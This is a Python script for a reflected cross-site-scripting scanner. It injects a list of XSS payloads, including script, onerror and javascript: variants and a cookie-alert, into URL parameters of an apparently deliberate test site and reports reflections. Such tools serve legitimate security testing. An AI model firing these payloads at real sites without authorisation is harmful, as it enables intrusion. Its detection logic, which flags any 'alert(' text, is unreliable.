import requests
from bs4 import BeautifulSoup
from colorama import Fore, Style
import urllib.parse
import time

class XSSScanner:
    def __init__(self):
        self.payloads = [
            # Basic script injections
            "<script>alert('XSS')</script>",
            "<script>alert(document.cookie)</script>",
            "><script>alert('XSS')</script>",
            
            # Without script tags
            "<img src=x onerror=alert('XSS')>",
            "<img src=x onerror=alert(document.domain)>",
            "<body onload=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            
            # Event handlers
            "' onmouseover='alert(1)",
            "\" onfocus='alert(1)",
            
            # JavaScript protocol
            "javascript:alert('XSS')",
            "JaVaScRiPt:alert('XSS')",
            
            # Encoded payloads
            "%3Cscript%3Ealert('XSS')%3C/script%3E",
            "&lt;script&gt;alert('XSS')&lt;/script&gt;"
        ]
        
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        }
    
    def extract_parameters(self, url):
        """Extract parameters from URL"""
        try:
            parsed = urllib.parse.urlparse(url)
            params = urllib.parse.parse_qs(parsed.query)
            return list(params.keys())
        except Exception as e:
            print(f"{Fore.YELLOW}[-] Error extracting parameters: {e}{Style.RESET_ALL}")
            return []
    
    def test_parameter(self, base_url, param, payload):
        """Test a specific parameter with payload"""
        try:
            # Parse the URL
            parsed = urllib.parse.urlparse(base_url)
            query_params = urllib.parse.parse_qs(parsed.query)
            
            # Replace the parameter value with payload
            query_params[param] = [payload]
            
            # Rebuild the URL
            new_query = urllib.parse.urlencode(query_params, doseq=True)
            test_url = urllib.parse.urlunparse(
                (parsed.scheme, parsed.netloc, parsed.path, 
                 parsed.params, new_query, parsed.fragment)
            )
            
            # Send request
            response = requests.get(test_url, headers=self.headers, timeout=10)
            
            # Check if payload appears in response (reflected XSS)
            if payload in response.text:
                return True, "Reflected XSS"
            
            # Check for common XSS indicators
            soup = BeautifulSoup(response.text, 'html.parser')
            text_lower = response.text.lower()
            
            if 'alert(' in text_lower or 'javascript:' in text_lower:
                return True, "Possible XSS"
            
            # Check for script tags that might have been injected
            scripts = soup.find_all('script')
            for script in scripts:
                if payload in str(script) or 'alert' in str(script).lower():
                    return True, "Script Injection"
            
            return False, "No XSS detected"
            
        except requests.exceptions.Timeout:
            return False, "Timeout"
        except requests.exceptions.RequestException as e:
            return False, f"Request error: {e}"
        except Exception as e:
            return False, f"Error: {e}"
    
    def test_url(self, url):
        """Test a single URL for XSS vulnerabilities"""
        print(f"\n{Fore.CYAN}[+] Testing URL: {url}{Style.RESET_ALL}")
        
        vulnerabilities = []
        params = self.extract_parameters(url)
        
        if not params:
            print(f"{Fore.BLUE}[-] No parameters found{Style.RESET_ALL}")
            return vulnerabilities
        
        print(f"[*] Found {len(params)} parameters: {', '.join(params)}")
        
        for param in params:
            print(f"  [*] Testing parameter: {param}")
            
            for payload in self.payloads[:3]:  # Test with first 3 payloads initially
                is_vulnerable, reason = self.test_parameter(url, param, payload)
                
                if is_vulnerable:
                    print(f"{Fore.RED}    [!] VULNERABLE: {param} with payload: {payload}{Style.RESET_ALL}")
                    print(f"        Reason: {reason}")
                    
                    vulnerabilities.append({
                        'type': 'XSS',
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'reason': reason,
                        'severity': 'High'
                    })
                    
                    # Stop testing this parameter if vulnerable
                    break
                else:
                    print(f"{Fore.GREEN}    [✓] Safe: {param} with payload{Style.RESET_ALL}")
                
                # Small delay to avoid overwhelming server
                time.sleep(0.5)
        
        return vulnerabilities
    
    def scan(self, urls):
        """Scan multiple URLs for XSS vulnerabilities"""
        print(f"{Fore.YELLOW}[*] Starting XSS Scan...{Style.RESET_ALL}")
        print(f"[*] Testing {len(urls)} URLs with {len(self.payloads)} payloads")
        print(f"[*] Using User-Agent: {self.headers['User-Agent'][:50]}...")
        
        all_vulnerabilities = []
        
        for i, url in enumerate(urls, 1):
            print(f"\n{Fore.MAGENTA}[{i}/{len(urls)}]{Style.RESET_ALL}")
            
            try:
                vulnerabilities = self.test_url(url)
                all_vulnerabilities.extend(vulnerabilities)
            except Exception as e:
                print(f"{Fore.RED}[-] Error testing {url}: {e}{Style.RESET_ALL}")
        
        return all_vulnerabilities

def main():
    """Main function to run the XSS scanner"""
    print(Fore.GREEN + "=" * 70 + Style.RESET_ALL)
    print(Fore.YELLOW + "🚀 ENHANCED XSS VULNERABILITY SCANNER" + Style.RESET_ALL)
    print(Fore.GREEN + "=" * 70 + Style.RESET_ALL)
    
    # Test URLs
    test_urls = [
        "http://testphp.vulnweb.com/search.php?test=1",
        "http://testphp.vulnweb.com/login.php?user=admin",
        "http://testphp.vulnweb.com/products.php?id=1"
    ]
    
    # Create scanner instance
    scanner = XSSScanner()
    
    # Run scan
    results = scanner.scan(test_urls)
    
    # Print summary
    print(Fore.GREEN + "\n" + "=" * 70 + Style.RESET_ALL)
    print(Fore.CYAN + "📊 SCAN SUMMARY" + Style.RESET_ALL)
    print(Fore.GREEN + "=" * 70 + Style.RESET_ALL)
    
    if results:
        print(f"{Fore.RED}[!] Found {len(results)} XSS vulnerabilities:{Style.RESET_ALL}")
        for i, vuln in enumerate(results, 1):
            print(f"\n  {i}. {vuln['type']} - {vuln['severity']}")
            print(f"     URL: {vuln['url']}")
            print(f"     Parameter: {vuln['parameter']}")
            print(f"     Payload: {vuln['payload'][:50]}...")
            print(f"     Reason: {vuln['reason']}")
    else:
        print(f"{Fore.GREEN}[✓] No XSS vulnerabilities found!{Style.RESET_ALL}")
    
    print(Fore.GREEN + "=" * 70 + Style.RESET_ALL)

if __name__ == "__main__":
    main()